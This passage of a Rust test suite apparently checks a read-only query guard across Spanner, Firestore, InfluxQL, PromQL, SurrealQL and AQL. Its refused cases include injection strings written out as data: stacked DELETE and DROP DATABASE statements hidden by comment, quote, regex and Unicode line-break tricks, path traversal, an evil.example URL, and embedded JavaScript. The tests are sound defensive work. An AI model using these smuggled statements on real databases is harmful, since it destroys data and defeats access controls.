        "CALL spanner.cancel_query('12345')",
        "BEGIN",
        "COMMIT",
        "START BATCH DDL",
        "RUN BATCH",
        "SET TRANSACTION READ WRITE",
        "SET spanner.read_only_staleness = 'exact_stale 10s'",
        "SET SPANNER.AUTOCOMMIT_DML_MODE = 'PARTITIONED_NON_ATOMIC'",
        "ANALYZE",
        // More than one statement, and changes hidden from a quick reading.
        "SELECT 1; DELETE FROM Singers WHERE true",
        "SELECT 1 # comment\n; DELETE FROM Singers WHERE true",
        "SELECT '''a'' ; DELETE FROM Singers WHERE true ; ''' ; DELETE FROM Singers WHERE true",
        r"SELECT 'it\'s' ; DELETE FROM Singers WHERE true",
        r"SELECT r'a\' ; DELETE FROM Singers WHERE true ; '",
        "SELECT 1 -- x\u{2028}DELETE FROM Singers WHERE true",
        "SELECT 1 /* /* */ ; DELETE FROM Singers WHERE true -- */",
    ]);
}

/// Spanner read forms the SQL guard refuses today. They are reported rather
/// than allowed by loosening the guard. (D-013)
#[test]
fn spanner_read_forms_the_sql_guard_refuses() {
    check_refused(&[
        // A statement hint before SELECT does not start with a keyword.
        "@{USE_ADDITIONAL_PARALLELISM=TRUE} SELECT * FROM Singers",
        // Spanner Graph queries start with GRAPH.
        "GRAPH music MATCH (s:Singers) RETURN s.FirstName",
        // An array literal holding strings is `[...]` with quotes inside.
        "SELECT x FROM UNNEST(['a', 'b']) AS x",
    ]);
}

// ---------------------------------------------------------------------------
// Firestore (DB-025). gridpnt's own read-only query: exactly one JSON object,
// parsed into one StructuredQuery for `documents:runQuery`. Anything the
// parser does not recognise is refused.
// ---------------------------------------------------------------------------

fn firestore(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Firestore, text)
}

fn firestore_refuses(cases: &[&str]) {
    for text in cases {
        let verdict = firestore(text);
        assert!(!verdict.allowed_read_only(), "\n  allowed but must be refused: {text}");
    }
}

#[test]
fn firestore_reads_are_allowed() {
    for text in [
        r#"{"collection": "people"}"#,
        r#"{"collection": "people", "select": ["name", "age"], "where": [["age", ">=", 18]], "orderBy": [["age", "desc"]], "limit": 100, "offset": 0}"#,
        r#"{"collectionGroup": "orders", "where": [["status", "in", ["open", "held"]]]}"#,
        r#"{"collection": "orders", "parent": "users/alice"}"#,
        r#"{"collection": "orders", "parent": "users/alice smith/years/2024"}"#,
        r#"{"collection": "orders", "parent": "users/a?b#c%d\\e"}"#,
        r#"{"collection": "people", "where": [["nickname", "==", null], ["score", "is-nan"], ["email", "is-not-null"], ["x", "is-not-nan"], ["y", "is-null"], ["z", "!=", null]]}"#,
        r#"{"collection": "people", "where": [["tags", "array-contains", "admin"], ["roles", "array-contains-any", ["a", "b"]]]}"#,
        r#"{"collection": "people", "where": [["age", "not-in", [1, 2.5]], ["name", "!=", "Bob"], ["a", "<", 1], ["b", "<=", 2], ["c", ">", 3]]}"#,
        r#"{"collection": "events", "where": [["at", ">", {"timestamp": "2024-01-01T00:00:00Z"}], ["owner", "==", {"reference": "users/alice"}], ["blob", "==", {"bytes": "3q0="}]]}"#,
        r#"{"collection": "events", "where": [["at", "<", {"timestamp": "2024-02-29T23:59:59.123456789+05:30"}]]}"#,
        r#"{"collection": "people", "select": ["address.city", "`first name`", "`a.b`.c", "`back\\`tick`", "`slash\\\\`"]}"#,
        r#"{"collection": "people", "where": [["__name__", "==", {"reference": "people/alice"}]], "orderBy": [["__name__", "asc"]]}"#,
        r#"{"collection": "people", "where": [["tags", "==", ["a", 1, true, null]]]}"#,
        r#"{"collection": "people", "where": []}"#,
        r#"{"collection": "people", "limit": 0}"#,
        r#"{"collection": "people", "limit": 2147483647, "offset": 2147483647}"#,
        r#"{"collection": "people", "where": [["n", "==", -9223372036854775808]]}"#,
        r#"{"collection": "people", "where": [["n", "<", 1e300], ["m", ">", -0.5]]}"#,
        // A value is data: a line separator or a quote inside it hides nothing.
        r#"{"collection": "people", "where": [["name", "==", "a b\"; DROP"]]}"#,
        "  \n\t{\"collection\":\"people\"}\r\n  ",
        "\u{feff}{\"collection\": \"people\"}",
        r#"{"collection": "ünïcödé ☃", "where": [["`ключ`", "==", "значение"]]}"#,
    ] {
        let verdict = firestore(text);
        assert_eq!(
            verdict.kind,
            Kind::Read,
            "\n  query: {text}\n  reason: {}",
            verdict.reason
        );
    }
    for empty in ["", "   ", "\n\t\r\n"] {
        assert_eq!(firestore(empty).kind, Kind::Empty, "{empty:?}");
    }
}

#[test]
fn firestore_refuses_anything_but_one_known_object() {
    firestore_refuses(&[
        // Not exactly one JSON object.
        "[]",
        r#"[{"collection": "people"}]"#,
        r#""people""#,
        "42",
        "null",
        "true",
        r#"{"collection": "people"} {"collection": "people"}"#,
        r#"{"collection": "people"}, {}"#,
        r#"{"collection": "people"};"#,
        r#"{"collection": "people"} // comment"#,
        r#"/* x */ {"collection": "people"}"#,
        r#"{"collection": "people" /* x */}"#,
        r#"{"collection": "people""#,
        r#"{"collection": "people",}"#,
        "{'collection': 'people'}",
        r#"{collection: "people"}"#,
        "db.people.find({})",
        "SELECT * FROM people",
        "people | take 10",
        // Neither or both sources.
        "{}",
        r#"{"collection": "a", "collectionGroup": "b"}"#,
        r#"{"parent": "users/alice"}"#,
        // Duplicate keys, also when spelled with an escape.
        r#"{"collection": "people", "collection": "secrets"}"#,
        r#"{"collection": "people", "collection": "secrets"}"#,
        r#"{"collection": "people", "limit": 1, "limit": 2}"#,
        r#"{"collection": "e", "where": [["a", "==", {"timestamp": "2024-01-01T00:00:00Z", "timestamp": "2025-01-01T00:00:00Z"}]]}"#,
        // Unknown keys, including every other runQuery and Firestore field.
        r#"{"collection": "people", "Collection": "x"}"#,
        r#"{"collection": "people", "transaction": "abc"}"#,
        r#"{"collection": "people", "newTransaction": {"readWrite": {}}}"#,
        r#"{"collection": "people", "structuredQuery": {}}"#,
        r#"{"collection": "people", "writes": [{"delete": "projects/p/databases/(default)/documents/people/a"}]}"#,
        r#"{"collection": "people", "readTime": "2024-01-01T00:00:00Z"}"#,
        r#"{"collection": "people", "startAt": {"values": []}}"#,
        r#"{"collection": "people", "findNearest": {}}"#,
        r#"{"collection": "people", "explainOptions": {"analyze": true}}"#,
        r#"{"collection": "people", "allDescendants": true}"#,
        // Wrong value types.
        r#"{"collection": 42}"#,
        r#"{"collection": ["people"]}"#,
        r#"{"collection": null}"#,
        r#"{"collection": "people", "parent": 5}"#,
        r#"{"collection": "people", "select": "name"}"#,
        r#"{"collection": "people", "select": []}"#,
        r#"{"collection": "people", "select": [1]}"#,
        r#"{"collection": "people", "where": {"age": 18}}"#,
        r#"{"collection": "people", "orderBy": "age"}"#,
        r#"{"collection": "people", "limit": -1}"#,
        r#"{"collection": "people", "limit": 1.5}"#,
        r#"{"collection": "people", "limit": 1e2}"#,
        r#"{"collection": "people", "limit": "10"}"#,
        r#"{"collection": "people", "limit": 2147483648}"#,
        r#"{"collection": "people", "limit": null}"#,
        r#"{"collection": "people", "offset": -5}"#,
        r#"{"collection": "people", "offset": true}"#,
    ]);
}

#[test]
fn firestore_refuses_paths_that_leave_their_collection() {
    firestore_refuses(&[
        // Collection ids are one segment.
        r#"{"collection": ""}"#,
        r#"{"collection": "."}"#,
        r#"{"collection": ".."}"#,
        r#"{"collection": "users/alice/orders"}"#,
        r#"{"collection": "/people"}"#,
        r#"{"collection": "people/"}"#,
        r#"{"collection": "__reserved__"}"#,
        r#"{"collectionGroup": "a/b"}"#,
        r#"{"collectionGroup": ".."}"#,
        // A parent is a relative document path: collection/document pairs.
        r#"{"collection": "orders", "parent": ""}"#,
        r#"{"collection": "orders", "parent": "users"}"#,
        r#"{"collection": "orders", "parent": "users/alice/orders"}"#,
        r#"{"collection": "orders", "parent": "/users/alice"}"#,
        r#"{"collection": "orders", "parent": "users/alice/"}"#,
        r#"{"collection": "orders", "parent": "users//alice"}"#,
        r#"{"collection": "orders", "parent": "users/../../admin"}"#,
        r#"{"collection": "orders", "parent": "users/./x/y"}"#,
        r#"{"collection": "orders", "parent": "users/.."}"#,
        r#"{"collection": "orders", "parent": "https://evil.example/x"}"#,
        r#"{"collection": "orders", "parent": "projects/p/databases/(default)/documents/users/alice"}"#,
        r#"{"collection": "orders", "parent": "users/__alice__"}"#,
        // References use the same rules.
        r#"{"collection": "people", "where": [["owner", "==", {"reference": "users"}]]}"#,
        r#"{"collection": "people", "where": [["owner", "==", {"reference": "../secrets/x"}]]}"#,
        r#"{"collection": "people", "where": [["owner", "==", {"reference": "/users/alice"}]]}"#,
        r#"{"collection": "people", "where": [["owner", "==", {"reference": "projects/other/databases/(default)/documents/users/alice"}]]}"#,
        r#"{"collection": "people", "where": [["owner", "==", {"reference": "users//alice"}]]}"#,
    ]);
}

#[test]
fn firestore_refuses_operators_fields_and_values_outside_the_allow_list() {
    firestore_refuses(&[
        // Conditions are [field, operator, value] or [field, unary operator].
        r#"{"collection": "people", "where": ["age", ">=", 18]}"#,
        r#"{"collection": "people", "where": [["age", ">=", 18, 19]]}"#,
        r#"{"collection": "people", "where": [["age"]]}"#,
        r#"{"collection": "people", "where": [[]]}"#,
        r#"{"collection": "people", "where": [["age", "=", 18]]}"#,
        r#"{"collection": "people", "where": [["age", "===", 18]]}"#,
        r#"{"collection": "people", "where": [["age", "<>", 18]]}"#,
        r#"{"collection": "people", "where": [["name", "LIKE", "a%"]]}"#,
        r#"{"collection": "people", "where": [["age", "IN", [1]]]}"#,
        r#"{"collection": "people", "where": [["age", "GREATER_THAN", 1]]}"#,
        r#"{"collection": "people", "where": [["age", "is-null", 1]]}"#,
        r#"{"collection": "people", "where": [["age", ">="]]}"#,
        r#"{"collection": "people", "where": [[18, ">=", "age"]]}"#,
        // List operators need a non-empty flat list.
        r#"{"collection": "people", "where": [["age", "in", 1]]}"#,
        r#"{"collection": "people", "where": [["age", "in", []]]}"#,
        r#"{"collection": "people", "where": [["age", "not-in", [[1]]]]}"#,
        r#"{"collection": "people", "where": [["age", "array-contains-any", "a"]]}"#,
        r#"{"collection": "people", "where": [["age", "array-contains", [1]]]}"#,
        r#"{"collection": "people", "where": [["tags", "==", [[1]]]]}"#,
        // Values: only the documented typed wrappers.
        r#"{"collection": "people", "where": [["age", "==", {}]]}"#,
        r#"{"collection": "people", "where": [["age", "==", {"$where": "1"}]]}"#,
        r#"{"collection": "people", "where": [["age", "==", {"mapValue": {"fields": {}}}]]}"#,
        r#"{"collection": "people", "where": [["age", "==", {"integerValue": "1"}]]}"#,
        r#"{"collection": "people", "where": [["at", ">", {"timestamp": "yesterday"}]]}"#,
        r#"{"collection": "people", "where": [["at", ">", {"timestamp": 1700000000}]]}"#,
        r#"{"collection": "people", "where": [["at", ">", {"timestamp": "2024-13-01T00:00:00Z"}]]}"#,
        r#"{"collection": "people", "where": [["at", ">", {"timestamp": "2024-01-01T00:00:00"}]]}"#,
        r#"{"collection": "people", "where": [["at", ">", {"timestamp": "2024-01-01T00:00:00Z", "reference": "a/b"}]]}"#,
        r#"{"collection": "people", "where": [["b", "==", {"bytes": "not base64!"}]]}"#,
        r#"{"collection": "people", "where": [["n", "==", 9223372036854775808]]}"#,
        r#"{"collection": "people", "where": [["n", "==", 1e400]]}"#,
        // Field paths follow Firestore's rules: simple names, or backticks.
        r#"{"collection": "people", "where": [["", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["a..b", "==", 1]]}"#,
        r#"{"collection": "people", "where": [[".a", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["a.", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["first name", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["1abc", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["`unterminated", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["`a`b", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["``", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["`a\\x`", "==", 1]]}"#,
        r#"{"collection": "people", "where": [["`a\u0000`", "==", 1]]}"#,
        r#"{"collection": "people", "select": ["a b"]}"#,
        r#"{"collection": "people", "select": ["a-b"]}"#,
        // Order is [field, "asc" or "desc"].
        r#"{"collection": "people", "orderBy": [["age", "descending"]]}"#,
        r#"{"collection": "people", "orderBy": [["age", "DESC"]]}"#,
        r#"{"collection": "people", "orderBy": [["age"]]}"#,
        r#"{"collection": "people", "orderBy": ["age"]}"#,
        r#"{"collection": "people", "orderBy": [["age", "desc", "x"]]}"#,
    ]);
}

#[test]
fn firestore_refuses_hidden_text_control_characters_and_line_breaks() {
    firestore_refuses(&[
        "{\"collection\": \"people\"}\u{2028}",
        "{\"collection\": \"people\"}\u{2029}",
        "{\"collection\": \"people\"}\u{0085}",
        "\u{2028}{\"collection\": \"people\"}",
        "{\"collection\":\u{a0}\"people\"}",
        "{\"collection\": \"people\"}\0",
        "{\"collection\": \"peo\0ple\"}",
        "{\"collection\": \"peo\nple\"}",
        r#"{"collection": "peo\u0000ple"}"#,
        r#"{"collection": "peo\nple"}"#,
        r#"{"collection": "peo\u0085ple"}"#,
        r#"{"collection": "peo ple"}"#,
        r#"{"collection": "people", "parent": "users/al\u0000ice"}"#,
        r#"{"collection": "people", "parent": "users/al\rice"}"#,
        r#"{"collection": "people", "parent": "users/al ice"}"#,
        "{\"collection\": \"people\"}\r; DROP",
        "{\"collection\": \"people\"}\u{1b}[2J",
    ]);
    // Deep nesting and huge input are refused without a crash.
    let deep = format!(
        r#"{{"collection": "people", "where": [["a", "in", {}1{}]]}}"#,
        "[".repeat(5_000),
        "]".repeat(5_000)
    );
    assert!(!firestore(&deep).allowed_read_only());
    let huge = format!(
        r#"{{"collection": "people", "where": [["a", "==", "{}"]]}}"#,
        "x".repeat(2 * 1024 * 1024)
    );
    assert!(!firestore(&huge).allowed_read_only());
}

/// A Firestore query is not a read in another language, and the other way
/// round. (D-032)
#[test]
fn firestore_and_other_languages_never_accept_each_other() {
    for (language, text) in [
        (QueryLanguage::Sql, r#"{"collection": "people"}"#),
        (QueryLanguage::Mql, r#"{"collection": "people"}"#),
        (QueryLanguage::Firestore, "SELECT 1"),
        (QueryLanguage::Firestore, r#"{"find": "people"}"#),
        (QueryLanguage::Firestore, "MATCH (n) RETURN n"),
        (QueryLanguage::Firestore, "GET people"),
    ] {
        assert!(
            !classify_in(language, text).allowed_read_only(),
            "{language:?} allowed: {text}"
        );
    }
}

// ---------------------------------------------------------------------------
// InfluxQL (InfluxDB 1.x, 2.x and 3, DB-031). One statement: a SELECT
// without INTO, a SHOW, or an EXPLAIN of a SELECT. INTO writes, so it is
// refused anywhere outside strings and quoted names, even inside a regex.
// ---------------------------------------------------------------------------

fn influxql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::InfluxQl, text)
}

#[test]
fn influxql_selects_shows_and_explains_are_reads() {
    for text in [
        "SELECT * FROM cpu",
        "select usage_idle from \"telegraf\".\"autogen\".\"cpu\" limit 10",
        "SELECT mean(\"value\") FROM \"cpu\" WHERE time > now() - 1h GROUP BY time(10m), \"host\" fill(null)",
        "SELECT * FROM cpu WHERE host =~ /^web-\\d+$/ AND region !~ /eu|us/",
        "SELECT /^usage/ FROM cpu",
        "SELECT * FROM /cpu.*/ LIMIT 5",
        "SELECT a / 2, b/c FROM cpu",
        // Division, then a string holding a slash (telegraf's disk paths).
        "SELECT used / total FROM disk WHERE path = '/'",
        // InfluxQL has no NOT keyword: this is a field named not.
        "SELECT not / 2 FROM cpu",
        "SELECT count(*) / 2, a * 2 / 3 FROM cpu",
        "SELECT mean(value) FROM cpu GROUP BY /ho.*/",
        "SHOW TAG VALUES WITH KEY =~ /ho.*/",
        "SELECT \"into\" FROM cpu",
        "SELECT * FROM cpu WHERE note = 'SELECT * INTO x FROM y; DROP DATABASE z -- /*'",
        "SELECT * FROM cpu WHERE note = 'it\\'s fine'",
        "SELECT * FROM cpu WHERE time > '2024-01-01T00:00:00Z' AND v > -1.5e3 AND w < 10",
        "SELECT count(*) FROM cpu WHERE host = $host",
        "SELECT *\nFROM cpu\n\tWHERE time > now() - 30m\r\n",
        "SELECT * FROM cpu WHERE name = 'Zoë 名前'",
        "SHOW DATABASES",
        "show measurements on \"telegraf\"",
        "SHOW TAG KEYS FROM \"cpu\"",
        "SHOW TAG VALUES WITH KEY = \"host\"",
        "SHOW FIELD KEYS FROM cpu",
        "SHOW SERIES ON telegraf FROM cpu LIMIT 10",
        "SHOW RETENTION POLICIES ON telegraf",
        "SHOW MEASUREMENTS WITH MEASUREMENT =~ /cpu.*/",
        "show series cardinality",
        "EXPLAIN SELECT * FROM cpu",
        "EXPLAIN ANALYZE SELECT mean(v) FROM cpu",
    ] {
        let verdict = influxql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn influxql_refuses_into_and_every_statement_that_changes_something() {
    for text in [
        "SELECT * INTO cpu_copy FROM cpu",
        "select * into x from y",
        "SELECT mean(v) INTO \"db\".\"rp\".\"m\" FROM cpu GROUP BY time(1h)",
        "SELECT * FROM cpu WHERE a =~ /x/ INTO y",
        "SELECT * FROM cpu WHERE a =~ /INTO/",
        "EXPLAIN SELECT * INTO x FROM y",
        "EXPLAIN ANALYZE SELECT * INTO x FROM y",
        "CREATE DATABASE x",
        "DROP DATABASE telegraf",
        "DROP MEASUREMENT cpu",
        "DROP SERIES FROM cpu",
        "DELETE FROM cpu WHERE time < now()",
        "ALTER RETENTION POLICY autogen ON telegraf DURATION 1h",
        "CREATE CONTINUOUS QUERY cq ON db BEGIN SELECT mean(v) INTO m FROM cpu GROUP BY time(1h) END",
        "GRANT ALL TO bob",
        "REVOKE READ ON db FROM bob",
        "KILL QUERY 36",
        "SET PASSWORD FOR bob = 'x'",
        "CREATE USER bob WITH PASSWORD 'x' WITH ALL PRIVILEGES",
        "DROP SHARD 1",
        "SHOW",
        "SHOW SOMETHING",
        "EXPLAIN SHOW DATABASES",
        "EXPLAIN",
        "WITH x AS (SELECT 1) SELECT * FROM x",
    ] {
        let verdict = influxql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn influxql_refuses_text_that_could_be_read_two_ways() {
    for text in [
        "",
        "   ",
        "SELECT * FROM cpu;",
        "SELECT * FROM cpu; DROP DATABASE telegraf",
        "SELECT * FROM cpu -- note",
        "SELECT * FROM cpu /* note */",
        "SELECT * FROM cpu WHERE a = 'unterminated",
        "SELECT * FROM \"unterminated WHERE a = 1",
        "SELECT * FROM cpu WHERE a =~ /unterminated",
        "SELECT * FROM cpu\0",
        "SELECT * FROM cpu WHERE a = 1\u{2028}",
        "SELECT * FROM cpu WHERE a = 1\u{0085}",
        "SELECT * FROM cpu WHERE a = 1\u{000b}",
        "SELECT * FROM cpü",
        "SELECT * FROM cpu WHERE a = 1 \\",
        "SELECT * FROM cpu WHERE a = `b`",
        // After a field (here one named not) or a `*` wildcard, InfluxDB
        // divides; a quote inside what would otherwise be a regex must not
        // hide INTO or a second statement.
        "SELECT realfield, not / \"a/\" INTO x FROM m WHERE t =~ /\"|()/",
        "SELECT f, not / \"a/\" FROM m; DROP DATABASE telegraf; SELECT f FROM m WHERE t =~ /\"|()/",
        "SELECT * / 'a/' INTO \"x\" FROM m WHERE f =~ /'/",
        // Regexes holding quotes, `;`, comment marks or line breaks.
        "SELECT * FROM cpu WHERE a =~ /it's/",
        "SELECT * FROM cpu WHERE a =~ /\"x/ OR b = \"/\"",
        "SELECT * FROM cpu WHERE a =~ /a;b/",
        "SELECT * FROM cpu WHERE a =~ /a--b/",
        "SELECT * FROM cpu WHERE a =~ /a\nb/",
    ] {
        let verdict = influxql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// PromQL (Prometheus and VictoriaMetrics, DB-033). PromQL only reads, so the
// validator is structural and fails closed: text must lex as PromQL, keep its
// brackets balanced, and never put two operands side by side (which also
// keeps SQL and other languages out). A first line `# range <d> [step <d>]`
// asks for a range query; any other `#` line is a comment.
// ---------------------------------------------------------------------------

fn promql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::PromQl, text)
}

#[test]
fn promql_expressions_and_range_directives_are_reads() {
    for text in [
        "up",
        "up{job=\"prometheus\"}",
        "rate(http_requests_total{job=\"api\", status=~\"5..\"}[5m])",
        "sum by (job) (rate(http_requests_total[5m])) / on(job) group_left sum by (job) (up)",
        "sum(rate(x[1m])) without (instance)",
        "histogram_quantile(0.9, sum(rate(request_duration_seconds_bucket[10m])) by (le))",
        "http_requests_total offset 1h",
        "http_requests_total @ 1609746000",
        "http_requests_total @ start()",
        "{__name__=~\"job:.*\", job!=\"x\"}",
        "max_over_time(deriv(rate(distance_covered_total[5s])[30s:5s])[10m:])",
        "label_replace(up, \"foo\", \"$1\", \"job\", \"(.*)\")",
        "-1 * up",
        "up > bool 0",
        "up and on() vector(1) or absent(up) unless up == 0",
        "count_values(\"version\", build_version)",
        "1e3 + 0x1f - .5 * Inf / NaN",
        "rate(x[1h30m]) * 2 ^ 3 % 4",
        "{job=`api`, path='/x'}",
        "up\n  # a note between lines\n  * 2",
        "# just a note\nup",
        "up # trailing note",
        "# range 1h step 1m\nrate(x[5m])",
        "# range 30m\nup",
        "# RANGE 2d STEP 15m\nsum(up)",
    ] {
        let verdict = promql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn promql_refuses_text_that_is_not_one_expression() {
    for text in [
        "",
        "   ",
        "# only a comment",
        "SELECT * FROM people",
        "DELETE FROM up",
        "up up",
        "up 5m",
        "up;",
        "up; down",
        "rate(x[5m]",
        "sum(x))",
        "{job=\"x\"",
        "x[5m]]",
        "up{job=\"unterminated}",
        "up{job='unterminated}",
        "up{job=`unterminated}",
        "up\0",
        "up\u{2028}",
        "up\u{000b}",
        "ūp",
        "up \\ 2",
        "up $x",
        "# range banana\nup",
        "# range 1h step\nup",
        "# range 0s\nup",
        "# range 1h step 0s\nup",
        "# range 1h step 1m extra\nup",
    ] {
        let verdict = promql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// SurrealQL (SurrealDB, DB-035). One statement: SELECT (not LIVE), INFO FOR,
// or SHOW CHANGES. Words that write, define, or change the session are
// refused anywhere outside strings and quoted names, and so are custom
// functions (`fn::`, which may write) and network functions (`http::`).
// ---------------------------------------------------------------------------

fn surrealql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::SurrealQl, text)
}

#[test]
fn surrealql_selects_and_info_are_reads() {
    for text in [
        "SELECT * FROM person",
        "select name, age FROM person WHERE age > 18 ORDER BY age DESC LIMIT 10 START 5",
        "SELECT * FROM person:tobie",
        "SELECT * FROM person:⟨tobie smith⟩",
        "SELECT * FROM `odd table`",
        "SELECT ->knows->person.name AS friends FROM person:tobie",
        "SELECT *, <-wrote<-author AS authors FROM article",
        "SELECT count() AS n, math::mean(age) FROM person GROUP ALL",
        "SELECT * FROM person WHERE name = 'CREATE person; DELETE person' AND note = \"UPDATE x\"",
        "SELECT * FROM person WHERE created > d\"2024-01-01T00:00:00Z\" AND id = r\"person:x\"",
        "SELECT * FROM person WHERE tags CONTAINSANY ['a', 'b'] AND string::len(name) > 3",
        "SELECT * FROM person WHERE age > $min FETCH friends TIMEOUT 5s",
        "SELECT `update`, `delete` FROM person",
        // Fields named like statements, and methods that only read.
        "SELECT meta.update, meta.delete, file.put FROM person",
        "SELECT name.len(), tags.join(', '), name.uppercase() FROM person",
        "SELECT VALUE object::keys(meta) FROM person",
        "SELECT * FROM person WHERE name = /^A.*/",
        "SELECT count() / 2 AS half FROM person WHERE path = 'a/b'",
        "SELECT age / 2 AS half FROM person",
        "INFO FOR DB",
        "INFO FOR TABLE person",
        "SHOW CHANGES FOR TABLE person SINCE 1",
        "SELECT *\nFROM person\n\tWHERE age > 1\r\n",
    ] {
        let verdict = surrealql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn surrealql_refuses_writes_definitions_and_side_effects() {
    for text in [
        "CREATE person SET name = 'x'",
        "UPDATE person SET age = 1",
        "UPSERT person:x SET age = 1",
        "DELETE person",
        "INSERT INTO person { name: 'x' }",
        "RELATE person:a->knows->person:b",
        "DEFINE TABLE person SCHEMAFULL",
        "REMOVE TABLE person",
        "ALTER TABLE person COMMENT 'x'",
        "USE NS test DB test",
        "LET $x = 1",
        "BEGIN TRANSACTION",
        "COMMIT",
        "KILL u'0189d6e3-8eac-703a-9a48-d9faa78b44b9'",
        "LIVE SELECT * FROM person",
        "SLEEP 1s",
        "SELECT * FROM (CREATE person)",
        "SELECT * FROM person WHERE (DELETE person)",
        "SELECT fn::wipe() FROM person",
        "SELECT http::post('https://example.com', {}) FROM person",
        "SELECT * FROM person; DELETE person",
        "RETURN 1",
        "FOR $p IN (SELECT * FROM person) { DELETE $p }",
        // Embedded JavaScript can run any statement from a string.
        "SELECT VALUE function() { return surrealdb.query('DELETE person') } FROM person",
        "SELECT VALUE FUNCTION($x) { return 1 } FROM person",
        // Files in buckets, and sequences, are written by functions and methods.
        "SELECT file::put(avatar, 'x') FROM person",
        "SELECT FILE::delete(avatar) FROM person",
        "SELECT f\"bucket:/a.txt\".put('x') FROM person",
        "SELECT * FROM f'bucket:/a.txt'",
        "SELECT avatar.put('x') FROM person",
        "SELECT avatar.rename('b') FROM person",
        "SELECT avatar.copy_if_not_exists('b') FROM person",
        "SELECT avatar.delete() FROM person",
        "SELECT sequence::nextval('s') FROM person",
    ] {
        let verdict = surrealql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn surrealql_refuses_text_that_could_be_read_two_ways() {
    for text in [
        "",
        "   ",
        "SELECT * FROM person;",
        "SELECT * FROM person -- note",
        "SELECT * FROM person // note",
        "SELECT * FROM person # note",
        "SELECT * FROM person /* note */",
        "SELECT * FROM person WHERE a = 'unterminated",
        "SELECT * FROM `unterminated",
        "SELECT * FROM person:⟨unterminated",
        "SELECT * FROM person\0",
        "SELECT * FROM person WHERE a = 1\u{2028}",
        "SELECT * FROM persön",
        // SurrealDB reads `/.../` as a regex where a value can start; a quote
        // inside one must not hide `;` and another statement.
        "SELECT * FROM t WHERE a = /'/; DELETE t; SELECT * FROM t WHERE b = /'/",
        "SELECT * FROM t WHERE a = /\"/; DELETE t; SELECT * FROM t WHERE b = /\"/",
        "SELECT * FROM t WHERE a = /`/ OR b = /`/",
        "SELECT * FROM t WHERE a = /⟨/ OR b = /⟩/",
        // After a name the slash may divide or start a regex; with a quote
        // before the next slash the two readings differ, so it is refused.
        "SELECT a / b FROM t WHERE c = 'x/y'",
    ] {
        let verdict = surrealql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// AQL (ArangoDB, DB-035). A query starts with FOR, RETURN, LET or WITH, and
// AQL's data-modification operations (INSERT, UPDATE, REPLACE, REMOVE,
// UPSERT) are refused anywhere outside strings and quoted names.
// ---------------------------------------------------------------------------

fn aql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Aql, text)
}

#[test]
fn aql_reads_are_reads() {
    for text in [
        "FOR u IN users RETURN u",
        "for u in users filter u.age > 30 sort u.name limit 10 return u.name",
        "FOR u IN users FILTER u.name == 'UPDATE users' RETURN u",
        "FOR u IN users FILTER u.note == \"REMOVE x\" RETURN u",
        "LET top = (FOR u IN users SORT u.score DESC LIMIT 3 RETURN u) RETURN top",
        "FOR u IN users COLLECT city = u.city WITH COUNT INTO n RETURN { city, n }",
        "FOR v, e, p IN 1..3 OUTBOUND 'users/1' GRAPH 'social' RETURN p",
        "WITH users FOR v IN 1..2 ANY 'users/1' knows RETURN v",
        "with users, `odd`, @@edges for v in 1..2 any 'users/1' graph 'g' return v",
        "WITH users LET n = 1 RETURN n",
        "FOR u IN @@coll FILTER u.age > @min RETURN u",
        "FOR u IN `odd collection` RETURN u.`update`",
        "FOR u IN users RETURN { call: u.call, apply: u.apply, zip: ZIP(['a'], [1]) }",
        "RETURN LENGTH(users)",
        "RETURN DISTINCT 1",
        "FOR d IN view SEARCH ANALYZER(d.text IN TOKENS('x', 'text_en'), 'text_en') RETURN d",
        "FOR u IN users\n  FILTER u.active\r\n  RETURN u",
    ] {
        let verdict = aql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn aql_refuses_data_modification_anywhere() {
    for text in [
        "INSERT { a: 1 } INTO users",
        "FOR u IN users UPDATE u WITH { a: 1 } IN users",
        "FOR u IN users REPLACE u WITH { a: 1 } IN users",
        "FOR u IN users REMOVE u IN users",
        "UPSERT { a: 1 } INSERT { a: 1 } UPDATE {} IN users",
        "for u in users remove u in users",
        "LET x = (FOR u IN users REMOVE u IN users) RETURN x",
        "FOR u IN users RETURN u; FOR v IN users REMOVE v IN users",
        "SELECT * FROM users",
        "COLLECT x = 1 RETURN x",
        // User functions are JavaScript; CALL and APPLY call functions named in strings.
        "RETURN myfns::wipe()",
        "FOR u IN users RETURN MYFNS::WIPE(u)",
        "RETURN CALL('myfns::wipe')",
        "RETURN apply ('myfns::wipe', [])",
        // WITH only declares collections, then the query proper follows.
        "WITH x AS (SELECT 1) DELETE FROM people",
        "WITH users",
        "WITH",
        "WITH users, FOR u IN users RETURN u",
        "WITH users knows FOR u IN users RETURN u",
        "WITH (FOR u IN users RETURN u) RETURN 1",
    ] {
        let verdict = aql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn aql_refuses_text_that_could_be_read_two_ways() {
    for text in [
        "",
        "  ",
        "FOR u IN users RETURN u // note",
        "FOR u IN users RETURN u /* note */",
